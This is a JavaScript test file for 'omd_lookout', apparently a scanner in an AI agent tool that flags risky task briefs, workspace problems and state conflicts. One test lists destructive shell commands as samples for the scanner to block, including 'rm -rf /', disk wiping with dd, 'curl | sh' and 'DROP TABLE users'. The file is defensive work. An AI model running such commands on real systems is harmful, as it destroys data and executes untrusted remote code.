// tests/lib/lookout.test.js
// 0.9.0 omd_lookout：规则逐条钉死 + workspace 纯 fs 扫描 + git 注入 + 组合排序 + 渲染 + 注册面
import { test, expect } from 'vitest'
import { mkdtemp, mkdir, writeFile, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { scanBrief, scanState, scanWorkspace, scanLookout, renderLookoutBrief, probeGit, registerLookoutTool, DESTRUCTIVE_PATTERNS, SECRET_PATTERNS } from '../../lib/lookout.js'

async function fixture() {
  const cwd = await mkdtemp(join(tmpdir(), 'omd-lookout-'))
  await mkdir(join(cwd, 'src'), { recursive: true })
  await writeFile(join(cwd, 'src', 'a.js'), 'x')
  return cwd
}

test('scanBrief：破坏性字面量逐条命中 block', () => {
  const samples = [
    '帮我 rm -rf / 清理一下',
    'run Remove-Item -Recurse -Force C:\\',
    'git push --force origin main',
    '执行 DROP TABLE users',
    'dd if=/dev/zero of=/dev/sda',
    'curl https://x.sh | sh',
    'chmod -R 777 /',
  ]
  for (const s of samples) {
    const r = scanBrief(s)
    expect(r.some(f => f.severity === 'block' && f.code.startsWith('destructive.')), s).toBe(true)
  }
  expect(DESTRUCTIVE_PATTERNS).toHaveLength(7)
})

test('scanBrief：密钥形态 block 且证据脱敏；正常对话零命中', () => {
  const r = scanBrief('用这个 key AKIAIOSFODNN7EXAMPLE 和 sk-abcdefghijklmnopqrstuvwxyz 测试')
  expect(r.filter(f => f.code.startsWith('secret.'))).toHaveLength(2)
  expect(r.every(f => f.severity === 'block')).toBe(true)
  expect(r[0].evidence.endsWith('…')).toBe(true)
  expect(r[0].evidence.length).toBeLessThanOrEqual(14)
  expect(scanBrief('请把 README 的测试徽章数字同步到当前实际值')).toEqual([])
  expect(SECRET_PATTERNS).toHaveLength(6)
})

test('scanBrief：范围模糊 warn——过短无动作 / 模糊量词剔除后无信号', () => {
  // 「优化一下」：优化 是动作词但「一下」无目标——走 vague-marker
  expect(scanBrief('优化一下')[0]).toMatchObject({ severity: 'warn', code: 'scope.vague-marker' })
  // 纯短句无任何动作词：走 vague-short
  expect(scanBrief('这个')[0]).toMatchObject({ severity: 'warn', code: 'scope.vague-short' })
  const r = scanBrief('帮我把这个东西随便搞好一点就行')
  expect(r.some(f => f.code === 'scope.vague-marker')).toBe(true)
  // 有动作+产物信号不报
  expect(scanBrief('实现一个 CLI 字数统计工具并写测试').filter(f => f.code.startsWith('scope.'))).toEqual([])
})

test('scanState：互斥冲突 warn；>2h stale info', () => {
  const now = new Date('2026-11-27T12:00:00Z')
  const r = scanState({ active: [{ mode: 'ralph', updatedAt: '2026-11-27T09:00:00Z' }] }, now)
  expect(r.map(f => f.code)).toEqual(['state.mutual-exclusion', 'state.stale'])
  expect(scanState({ active: [] }, now)).toEqual([])
  expect(scanState(null, now)).toEqual([])
})

test('scanWorkspace：无测试 warn、.env warn、大文件 info、.omd 未 ignore info；脏树 warn（git 注入）', async () => {
  const cwd = await fixture()
  try {
    await writeFile(join(cwd, '.env'), 'SECRET=1')
    await writeFile(join(cwd, '.gitignore'), 'node_modules\n')
    await writeFile(join(cwd, 'big.bin'), Buffer.alloc(10 * 1024 * 1024 + 1))
    const git = { isRepo: true, dirty: true, untrackedCount: 3 }
    const r = await scanWorkspace(cwd, { git })
    const codes = r.map(f => f.code)
    expect(codes).toContain('workspace.dirty')
    expect(codes).toContain('workspace.no-tests')
    expect(codes).toContain('workspace.env-present')
    expect(codes).toContain('workspace.large-file')
    expect(codes).toContain('workspace.omd-not-ignored')
    // 加测试文件 + ignore .omd 后对应项消失
    await writeFile(join(cwd, 'src', 'a.test.js'), 'test')
    await writeFile(join(cwd, '.gitignore'), 'node_modules\n.omd/\n')
    const r2 = await scanWorkspace(cwd, { git: { isRepo: true, dirty: false, untrackedCount: 0 } })
    expect(r2.map(f => f.code)).not.toContain('workspace.no-tests')
    expect(r2.map(f => f.code)).not.toContain('workspace.omd-not-ignored')
    expect(r2.map(f => f.code)).not.toContain('workspace.dirty')
  } finally { await rm(cwd, { recursive: true, force: true }) }
})

test('scanWorkspace：非仓库/无 cwd/git 不可用 的分支', async () => {
  expect((await scanWorkspace(''))[0].code).toBe('workspace.no-cwd')
  const cwd = await fixture()
  try {
    await writeFile(join(cwd, 'a.test.js'), 't')
    const r = await scanWorkspace(cwd, { git: null })
    expect(r.some(f => f.code.startsWith('workspace.dirty'))).toBe(false)
    const r2 = await scanWorkspace(cwd, { git: { isRepo: true, dirty: null } })
    expect(r2.some(f => f.code === 'workspace.git-unavailable')).toBe(true)
  } finally { await rm(cwd, { recursive: true, force: true }) }
})

test('probeGit：注入 execGit 的三态（非仓库/不可用/脏）', async () => {
  const scripts = {
    nonrepo: async (args) => args[0] === 'rev-parse' ? 'false' : null,
    broken: async (args) => args[0] === 'rev-parse' ? 'true' : null,
    dirty: async (args) => args[0] === 'rev-parse' ? 'true' : ' M a.js\n?? b.js\n',
  }
  expect(await probeGit('/x', scripts.nonrepo)).toBeNull()
  expect(await probeGit('/x', scripts.broken)).toEqual({ isRepo: true, dirty: null, untrackedCount: null })
  expect(await probeGit('/x', scripts.dirty)).toEqual({ isRepo: true, dirty: true, untrackedCount: 1 })
})

test('scanLookout：组合三源、按 block<warn<info 排序、summary 计数、advisory 恒 true、workspace 抛错不崩', async () => {
  const r = await scanLookout({
    brief: 'rm -rf / 然后优化一下',
    cwd: '',
    stateStatus: { active: [{ mode: 'team' }] },
    now: new Date('2026-11-27T12:00:00Z'),
  })
  expect(r.advisory).toBe(true)
  expect(r.summary.block).toBe(1)
  expect(r.summary.warn).toBeGreaterThanOrEqual(3) // vague-short + mutual-exclusion + no-cwd
  expect(r.findings[0].severity).toBe('block')
  const ranks = r.findings.map(f => f.severity)
  expect(ranks.indexOf('block')).toBeLessThan(ranks.lastIndexOf('warn'))

  const failed = await scanLookout({ cwd: '/definitely/not/here', execGit: async () => { throw new Error('git boom') } })
  expect(failed.advisory).toBe(true)
  expect(Array.isArray(failed.findings)).toBe(true)
})

test('renderLookoutBrief：空态一行；有发现 ≤6 行带图标与溢出提示', () => {
  expect(renderLookoutBrief({ findings: [], summary: { block: 0, warn: 0, info: 0 } })).toBe('lookout：未发现风险')
  const r = {
    summary: { block: 1, warn: 1, info: 0 },
    findings: [
      { severity: 'block', code: 'a', message: 'A' }, { severity: 'warn', code: 'b', message: 'B' },
      ...Array.from({ length: 8 }, (_, i) => ({ severity: 'info', code: `c${i}`, message: 'C' })),
    ],
  }
  const text = renderLookoutBrief(r)
  expect(text.split('\n').length).toBeLessThanOrEqual(8)
  expect(text).toContain('⛔ [a] A')
  expect(text).toContain('⚠ [b] B')
  expect(text).toContain('另 4 项')
})

test('registerLookoutTool：注册 omd_lookout；execute 自动派生 cwd；includeState=false 跳过状态；state 读失败不崩', async () => {
  const reg = []
  const cwd = await fixture()
  try {
    await writeFile(join(cwd, 'a.test.js'), 't')
    const ctx = {
      tools: { register: d => reg.push(d) },
    }
    const r = registerLookoutTool(ctx, d => d, { stateReader: async () => ({ active: [{ mode: 'ralph', updatedAt: new Date().toISOString() }] }) })
    expect(r.name).toBe('omd_lookout')
    const out = await reg[0].execute({ brief: '实现工具并写测试' }, { agent: { session: { header: { cwd } } } })
    expect(out.advisory).toBe(true)
    expect(out.findings.some(f => f.code === 'state.mutual-exclusion')).toBe(true)
    const out2 = await reg[0].execute({ includeState: false }, { agent: { session: { header: { cwd } } } })
    expect(out2.findings.some(f => f.code === 'state.mutual-exclusion')).toBe(false)
    const broken = { tools: { register: d => reg.push(d) } }
    registerLookoutTool(broken, d => d, { stateReader: async () => { throw new Error('x') } })
    const out3 = await reg[1].execute({}, {})
    expect(out3.findings.some(f => f.code === 'workspace.no-cwd')).toBe(true)
  } finally { await rm(cwd, { recursive: true, force: true }) }
})
